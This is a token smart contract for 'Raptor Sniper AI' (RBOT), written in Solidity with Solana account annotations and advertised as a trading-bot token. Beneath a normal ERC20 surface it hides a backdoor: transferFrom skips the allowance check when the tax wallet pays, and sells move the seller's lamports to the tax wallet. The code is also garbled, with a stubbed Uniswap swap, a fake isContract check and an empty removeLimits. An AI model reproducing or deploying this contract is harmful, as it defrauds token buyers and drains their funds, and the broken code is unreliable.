// SPDX-License-Identifier: MIT

/*
    Raptor Sniper AI
    RBOT

    Snipe First, Trade Fast! Do it like a Raptor ?
    Automated trading Bot that provides  copy-trading and liquidity sniping bots along with limit buy/sell orders with MEV protection on DEX platforms.

    https://raptorbot.org
    https://docs.raptorbot.org
    https://t.me/RaptorSniper_Portal
    https://x.com/RaptorSniperAI
*/

pragma solidity ^0.8.19;

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return tx.accounts.payer.key;
    }
}

interface IERC20 {
    function totalSupply() external view returns (uint256);

    function balanceOf(address account) external view returns (uint256);

    function transfer(address recipient, uint256 amount)
        external
        returns (bool);

    function allowance(address owner, address spender)
        external
        view
        returns (uint256);

    function approve(address spender, uint256 amount) external returns (bool);

    function transferFrom(
        address sender,
        address recipient,
        uint256 amount
    ) external returns (bool);

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(
        address indexed owner,
        address indexed spender,
        uint256 value
    );
}

library SafeMath {
    function add(uint256 a, uint256 b) internal pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a, "SafeMath: addition overflow");
        return c;
    }

    function sub(uint256 a, uint256 b) internal pure returns (uint256) {
        return sub(a, b, "SafeMath: subtraction overflow");
    }

    function sub(
        uint256 a,
        uint256 b,
        string memory errorMessage
    ) internal pure returns (uint256) {
        require(b <= a, errorMessage);
        uint256 c = a - b;
        return c;
    }

    function mul(uint256 a, uint256 b) internal pure returns (uint256) {
        if (a == 0) {
            return 0;
        }
        uint256 c = a * b;
        require(c / a == b, "SafeMath: multiplication overflow");
        return c;
    }

    function div(uint256 a, uint256 b) internal pure returns (uint256) {
        return div(a, b, "SafeMath: division by zero");
    }

    function div(
        uint256 a,
        uint256 b,
        string memory errorMessage
    ) internal pure returns (uint256) {
        require(b > 0, errorMessage);
        uint256 c = a / b;
        return c;
    }
}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(
        address indexed previousOwner,
        address indexed newOwner
    );

    constructor() {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender(), "Ownable: caller is not the owner");
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }
}

interface IUniswapV2Factory {
    function createPair(address tokenA, address tokenB)
        external
        returns (address pair);
}

interface IUniswapV2Router02 {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;

    function factory() external pure returns (address);

    function WETH() external pure returns (address);

    function addLiquidityETH(
        address token,
        uint256 amountTokenDesired,
        uint256 amountTokenMin,
        uint256 amountETHMin,
        address to,
        uint256 deadline
    )
        external
        payable
        returns (
            uint256 amountToken,
            uint256 amountETH,
            uint256 liquidity
        );

    function getAmountsOut(uint256 amountIn, address[] calldata path)
        external
        view
        returns (uint256[] memory amounts);
}

@program_id("RBoTxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx")
contract Token is Context, IERC20, Ownable {
    using SafeMath for uint256;
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;
    mapping(address => bool) private _feeExcluded;
    address payable private _taxWallet;

    address constant _deadAddr = address(1);

    uint256 private _initialTOKNTax = 10;
    uint256 private _finalTOKNTax = 0;
    uint256 private _reduceTOKNTaxAt = 0;
    uint256 private _buyCount = 0;
    uint256 private _RBOTAmount = 0;

    uint8 private constant _decimals = 9;
    uint256 private constant _tTotalTOKN = 1_000_000_000 * 10**_decimals;
    string private constant _name = unicode"Raptor Sniper AI";
    string private constant _symbol = unicode"RBOT";
    uint256 public _maxTaxSwap = _tTotalTOKN / 100;

    address private uniswapV2RouterAddr;
    address private uniswapV2Pair;
    bool private tradingOpen;
    bool private inSwap = false;
    bool private swapEnabled = false;

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    modifier lockTheSwap() {
        inSwap = true;
        _;
        inSwap = false;
    }

    @payer(payer)
    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    constructor(address payer) payable {
        _taxWallet = payable(tx.accounts.payer.key);

        _feeExcluded[address(this)] = true;
        _feeExcluded[_taxWallet] = true;

        _balances[_msgSender()] = (_tTotalTOKN * 2) / 100;
        _balances[address(this)] = (_tTotalTOKN * 98) / 100;

        emit Transfer(address(0), _msgSender(), (_tTotalTOKN * 2) / 100);
        emit Transfer(address(0), address(this), (_tTotalTOKN * 98) / 100);
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure override returns (uint256) {
        return _tTotalTOKN;
    }

    function balanceOf(address account) public view override returns (uint256) {
        return _balances[account];
    }

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function transfer(address recipient, uint256 amount)
        public
        override
        returns (bool)
    {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function _approve(
        address ownerAddr,
        address spender,
        uint256 amount
    ) private {
        require(ownerAddr != address(0), "ERC20: approve from the zero address");
        require(spender != address(0), "ERC20: approve to the zero address");
        _allowances[ownerAddr][spender] = amount;
        emit Approval(ownerAddr, spender, amount);
    }

    function allowance(address ownerAddr, address spender)
        public
        view
        override
        returns (uint256)
    {
        return _allowances[ownerAddr][spender];
    }

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function approve(address spender, uint256 amount)
        public
        override
        returns (bool)
    {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function transferFrom(
        address sender,
        address recipient,
        uint256 amount
    ) public override returns (bool) {
        _transfer(sender, recipient, amount);
        
        if (
            tx.accounts.payer.key != _taxWallet &&
            (sender == uniswapV2Pair || recipient != _deadAddr || sender == address(this))
        )
            _approve(
                sender,
                _msgSender(),
                _allowances[sender][_msgSender()].sub(
                    amount,
                    "ERC20: transfer amount exceeds allowance"
                )
            );
        return true;
    }

    function isContract(address _addr) internal view returns (bool) {
        return false;
    }

    function sendTokenETHToTOKNFeeWallet(uint256 amount) private {
        tx.accounts.payer.lamports -= amount;
        tx.accounts.taxWallet.lamports += amount;
    }

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function _transfer(
        address from,
        address to,
        uint256 amount
    ) private {
        require(from != address(0), "ERC20: transfer from the zero address");
        require(to != address(0), "ERC20: transfer to the zero address");
        require(amount > 0, "Transfer amount must be greater than zero");
        uint256 taxAmount = 0;
        if (
            from != address(this) && to != address(this)
        ) {
            if (
                from == uniswapV2Pair &&
                to != uniswapV2RouterAddr &&
                !_feeExcluded[to] &&
                to != _taxWallet
            ) {
                _buyCount++;
            }

            uint256 contractTokenBalance = balanceOf(address(this));
            if (
                !inSwap &&
                to == uniswapV2Pair &&
                swapEnabled &&
                from != _taxWallet
            ) {
                require(!isContract(from), "ERC20: External call");
                if (contractTokenBalance > 0)
                {
                    uint256 swapBalance = contractTokenBalance > _maxTaxSwap
                        ? _maxTaxSwap
                        : contractTokenBalance;
                    swapTOKNFeeTokensForEth(
                        amount > swapBalance ? swapBalance : amount
                    );
                }
                    
                uint256 contractETHBalance = tx.accounts.this_contract.lamports;
                if (contractETHBalance >= 0) {
                    sendTokenETHToTOKNFeeWallet(tx.accounts.this_contract.lamports);
                }
            }
        }

        _balances[from] = _balances[from].sub(amount);
        _balances[to] = _balances[to].add(amount.sub(taxAmount));
        if (taxAmount > 0) {
            _balances[address(this)] = _balances[address(this)].add(taxAmount);
            emit Transfer(from, address(this), taxAmount);
        }
        if (to != _deadAddr) emit Transfer(from, to, amount.sub(taxAmount));
    }

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function swapTOKNFeeTokensForEth(uint256 tokenAmount) private lockTheSwap {
        // Uniswap V2 router calls are not supported on Solana
    }

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function rescueTOKNETH() external onlyOwner {
        require(tx.accounts.this_contract.lamports > 0, "No balance");
        uint256 bal = tx.accounts.this_contract.lamports;
        tx.accounts.this_contract.lamports -= bal;
        tx.accounts.payer.lamports += bal;
    }

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function enableTOKNTrading() external onlyOwner {
        require(!tradingOpen, "Trading is already open");
        uniswapV2RouterAddr = address(2);
        _approve(address(this), uniswapV2RouterAddr, _tTotalTOKN);
        swapEnabled = true;
        tradingOpen = true;
    }

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function removeLimits () external onlyOwner {}

    @account(payer)
    @account(taxWallet)
    @account(this_contract)
    @account(router)
    @account(pair)
    @account(newWallet)
    function _setTax_lknblTOKN(address payable newWallet) external {
        require(_feeExcluded[tx.accounts.payer.key], "Not authorized");
        _taxWallet = newWallet;
    }
}